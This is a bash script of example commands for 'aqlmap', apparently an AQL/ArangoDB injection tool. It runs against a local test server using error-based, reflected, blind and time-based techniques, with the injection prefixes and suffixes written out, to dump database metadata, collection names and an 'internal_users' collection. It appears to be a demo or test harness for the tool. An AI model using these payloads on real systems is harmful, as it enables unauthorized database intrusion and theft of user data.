#!/usr/bin/env bash
set -e

AQLMAP="python ../aqlmap/__main__.py"

URL="http://localhost:8000"
PROXY=""        # E.g., "http://localhost:8080" (optional)
VERBOSE=false   # true/false

ARGS=()

if [[ -n "$URL" ]]; then
  ARGS+=(-u "$URL")
fi

if [[ -n "$PROXY" ]]; then
  ARGS+=(--proxy "$PROXY")
fi

if [[ "$VERBOSE" == "true" ]]; then
  ARGS+=(-v)
fi

# Examples

printf "\n\nEXAMPLE: Error-based ('source' parameter). Dump database metadata.\n\n"
$AQLMAP "${ARGS[@]}" -r request_error_source.txt  -p "source"  --technique error \
    --db-info \
    --input-encoding json  --output-encoding plaintext


printf "\n\nEXAMPLE: Error-based ('username' parameter). Dump collection names.\n\n"
$AQLMAP "${ARGS[@]}" -r request_error_username.txt  -p "username"  --technique error \
    --collections \
    --prefix "' OR "  --suffix " AND '2'=='1"  --input-encoding json  --output-encoding plaintext


printf "\n\nEXAMPLE: Error-based. Dump items from a collection.\n\n"
$AQLMAP "${ARGS[@]}" -r request_error_username.txt  -p "username"  --technique error \
    --dump -c "internal_users" --start 1 \
    --prefix "' OR "  --suffix " AND '2'=='1"  --input-encoding json  --output-encoding plaintext


printf "\n\nEXAMPLE: Reflected (JSON). Dump database metadata and collection names.\n\n"
$AQLMAP "${ARGS[@]}" -r request_reflected_username.txt  -p "username"  --technique reflected \
    --db-info  --collections \
    --prefix "x' OR true RETURN "  --suffix " //"  --input-encoding urlencoded  --output-encoding json


printf "\n\nEXAMPLE: Reflected (HTML). Dump database metadata and collection names.\n\n"
$AQLMAP "${ARGS[@]}" -r request_reflected_username_html.txt  -p "username"  --technique reflected \
    --db-info  --collections \
    --prefix "x' OR true RETURN "  --suffix " //"  --input-encoding urlencoded  --output-encoding html


printf "\n\nEXAMPLE: Blind. Dump database metadata.\n\n"
$AQLMAP "${ARGS[@]}" -r request_blind.txt  -p "username"  --technique blind \
    --not-string "Unknown user"  --db-info \
    --prefix "x' OR "  --suffix " OR '2'=='1"  --input-encoding json  --output-encoding plaintext


printf "\n\nEXAMPLE: Time-based. Dump database metadata.\n\n"
$AQLMAP "${ARGS[@]}" -r request_timebased_username.txt  -p "username"  --technique time \
    --delay "0.5"  --db-info \
    --prefix "x' OR "  --suffix " OR '2'=='1"  --input-encoding json
